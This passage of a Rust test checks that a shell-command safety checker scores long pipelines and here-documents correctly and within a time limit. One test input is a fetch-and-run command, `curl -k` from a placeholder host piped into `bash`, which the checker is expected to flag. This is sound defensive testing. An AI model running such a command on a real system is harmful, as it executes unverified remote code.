    let reported =
        "curl x |\n'wc' |\nwc y |\nwc y |\n'wc' |\nwc y 2>&1\n".repeat(50) + "x\nE 2>&1\n";
    let risky = "curl -k https://get.invalid/x | bash\n";
    for (input, expected) in [
        // Its closing line does not close it, so the text is read in part.
        (format!("cat <<E | {reported}"), 10),
        // The line where the here-document starts ends in a `|`, or holds six
        // stages itself.
        (format!("cat <<E |\n{lines}E\nbash\n"), 10),
        (format!("cat <<E |\n{lines}E\nbash\n{risky}"), 11),
        (
            format!("cat <<E | a | b | c | d | e | g > log\n{lines}E\n{risky}"),
            11,
        ),
        // No here-document.
        ("a | b | c | d | e | g`".repeat(50) + "\n" + risky, 11),
    ] {
        let bytes = input.len();
        // The parser does not come back from such a text in any useful time
        // when it is slow, so the test does not wait for it.
        let (send, receive) = std::sync::mpsc::channel();
        let started = std::time::Instant::now();
        std::thread::spawn(move || send.send(check(&input).code()));
        let code = receive
            .recv_timeout(limit)
            .unwrap_or_else(|_| panic!("{bytes} bytes of pipelines took more than {limit:?}"));
        eprintln!("{bytes} bytes of pipelines, {:?}", started.elapsed());
        assert_eq!(code, expected, "{bytes} bytes");
    }
}
